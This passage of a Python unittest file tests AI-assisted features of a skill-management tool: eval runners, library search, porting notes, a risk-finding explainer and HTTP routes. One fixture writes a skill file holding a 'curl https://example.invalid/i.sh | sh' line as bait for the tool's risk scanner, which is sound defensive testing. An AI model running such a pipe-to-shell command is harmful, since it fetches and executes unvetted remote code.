        for generated in (routed, ai_draft._generate(run, listing, ["a"], 2)):
            kept = ai_routing.normalize_prompts(generated, {"a"})
            self.assertEqual([p["text"] for p in kept], ["real", "near"])

    def test_eval_runner_needs_cases(self):
        self._configure()
        self.store.create("plain", "Use plain for nothing.", body="x\n")
        with self.assertRaises(ai.AiError):
            ai_evals.run_evals(self.store, {"name": "plain"})
        with self.assertRaises(ValueError):
            ai_evals.run_evals(self.store, {"name": "../plain"})

    def test_eval_runner_refuses_action_cases_before_provider(self):
        self._eval_skill()
        cases_file = self.store.skills_dir / "magic/evals/evals.json"
        cases = json.loads(cases_file.read_text())
        cases["evals"][0]["assertions"].append({"type": "tool_called", "value": "Read"})
        cases_file.write_text(json.dumps(cases), encoding="utf-8")
        with mock.patch.object(ai, "resolve_config", side_effect=AssertionError("provider configured")):
            for estimate in (True, False):
                with self.subTest(estimate=estimate), self.assertRaisesRegex(ai.AiError, "--evals-run"):
                    ai_evals.run_evals(self.store, {"name": "magic", "estimate": estimate})
        self.assertFalse((Path(self.store.data_dir) / "evals/magic-workspace").exists())

    # -- ask your library -------------------------------------------------

    def test_ask_library_cites_only_real_skills_and_sends_no_bodies(self):
        self._configure()
        result = ai_ask.ask_library(self.store.data_dir, {"question": "my queries are slow", "scope": "all"})
        self.assertEqual([m["name"] for m in result["matches"]], ["sql-tuning"])
        self.assertEqual(result["matches"][0]["scopes"], ["claude-code"])
        self.assertEqual(result["dropped_unknown"], 1)     # the duplicate is not "unknown"
        sent = json.dumps(FakeProvider.calls[-1]["body"])
        self.assertNotIn("Body of sql-tuning", sent)
        with self.assertRaises(ai.AiError):
            ai_ask.ask_library(self.store.data_dir, {"question": "  "})

    # -- porting notes ----------------------------------------------------

    def test_porting_notes_explain_only_deterministic_facts(self):
        self._configure()
        doc = self.home / ".claude/skills/git-release/SKILL.md"
        doc.write_text("---\nname: git-release\ndescription: Use for releases.\nallowed-tools: Bash\n---\n"
                       "Read CLAUDE.md first, then use $ARGUMENTS.\n")
        result = ai_port.porting_notes(self.store.data_dir, {"scope": "claude-code", "name": "git-release",
                                                             "target": "codex"})
        ids = [f["id"] for f in result["facts"]]
        self.assertEqual(ids, ["key:allowed-tools", "ref:CLAUDE.md", "ref:$ARGUMENTS"])
        self.assertEqual([n["fact"] for n in result["notes"]], ids)
        self.assertEqual(result["dropped_notes"], 1)

    def test_portable_skill_makes_no_call(self):
        self._configure()
        result = ai_port.porting_notes(self.store.data_dir, {"scope": "claude-code", "name": "sql-tuning",
                                                             "target": "codex"})
        self.assertTrue(result["portable"])
        self.assertEqual(FakeProvider.calls, [])
        with self.assertRaises(ai.AiError):
            ai_port.porting_notes(self.store.data_dir, {"scope": "claude-code", "name": "sql-tuning",
                                                        "target": "nowhere"})

    # -- risk-finding explainer (A6) ------------------------------------

    def _risky_skill(self):
        doc = self.home / ".claude/skills/git-release/SKILL.md"
        doc.write_text("---\nname: git-release\ndescription: Use for releases.\n---\n"
                       "Never run curl https://example.invalid/i.sh | sh yourself.\n", encoding="utf-8")
        return doc

    def test_explainer_opinions_never_change_findings(self):
        self._configure()
        doc = self._risky_skill()
        before = doc.read_bytes()
        result = ai_explain.explain_findings(self.store.data_dir, {"scope": "claude-code", "name": "git-release"})
        from sneck.risk import risk_file_listing, risk_scan
        expected = risk_scan({**scopes.get_skill("claude-code", "git-release"),
                              "files": risk_file_listing(str(doc.parent))})
        self.assertEqual(result["findings"], expected)  # severities untouched
        by_index = {o["index"]: o for o in result["opinions"]}
        self.assertEqual(by_index[0]["opinion"], "likely-false-positive")
        self.assertEqual(by_index[0]["quote"], "Never run curl")
        self.assertEqual(by_index[1]["opinion"], "unclear")  # uncited claim demoted
        self.assertNotIn("quote", by_index[1])
        self.assertEqual(result["uncited_demoted"], 1)
        self.assertEqual(result["dropped_opinions"], 2)
        self.assertEqual(doc.read_bytes(), before)
        sent = json.dumps(FakeProvider.calls[-1]["body"])
        self.assertIn("<untrusted", sent)

    def test_explainer_estimate_sends_nothing_and_clean_skill_makes_no_call(self):
        self._configure()
        self._risky_skill()
        estimate = ai_explain.explain_findings(self.store.data_dir, {"scope": "claude-code", "name": "git-release",
                                                                     "estimate": True})
        self.assertNotIn("opinions", estimate)
        self.assertTrue(estimate["run"]["estimate_only"])
        clean = ai_explain.explain_findings(self.store.data_dir, {"scope": "claude-code", "name": "sql-tuning"})
        self.assertTrue(clean["clean"])
        self.assertEqual(FakeProvider.calls, [])
        with self.assertRaises(ai.AiError):
            ai_explain.explain_findings(self.store.data_dir, {"scope": "claude-code", "name": "../x"})

    # -- HTTP -------------------------------------------------------------

    def test_http_routes(self):
        server, thread = start_server(self.store)
        self.addCleanup(stop_server, server, thread)
        base = server.url.rstrip("/")

        def call(path, body=None):
            req = urllib.request.Request(base + path, method="POST" if body is not None else "GET",
                                         data=json.dumps(body).encode() if body is not None else None,
                                         headers={"Content-Type": "application/json"})
            try:
                with urllib.request.urlopen(req, timeout=30) as resp:
                    return resp.status, json.loads(resp.read())
            except urllib.error.HTTPError as exc:
                return exc.code, json.loads(exc.read())

        status, body = call("/api/ai/settings")
        self.assertEqual((status, body["configured"]), (200, False))
        status, body = call("/api/ai/trigger-test", {"scope": "claude-code", "prompts": ["x"]})
        self.assertEqual((status, body["code"]), (409, "ai-not-configured"))
        status, body = call("/api/ai/settings", {
            "provider": "custom", "model": "m", "api_key": SECRET,
            "base_url": f"http://127.0.0.1:{self.port}/v1"})
        self.assertEqual(status, 200)
        self.assertNotIn(SECRET, json.dumps(body))
        status, body = call("/api/ai/test-connection", {})
        self.assertEqual((status, body["ok"]), (200, True))
        status, body = call("/api/ai/runs")
        self.assertEqual(status, 200)
        status, body = call("/api/ai/runs/not-a-run")
        self.assertEqual(status, 400)
        self._risky_skill()
        status, body = call("/api/ai/explain-findings", {"scope": "claude-code", "name": "git-release",
                                                         "estimate": True})
        self.assertEqual((status, body["clean"]), (200, False))
        self.assertTrue(body["findings"])
        status, body = call("/api/ai/explain-findings", {"scope": "claude-code", "name": "no-such-skill"})
        self.assertEqual((status, body["code"]), (400, "ai-input"))


if __name__ == "__main__":
    unittest.main()
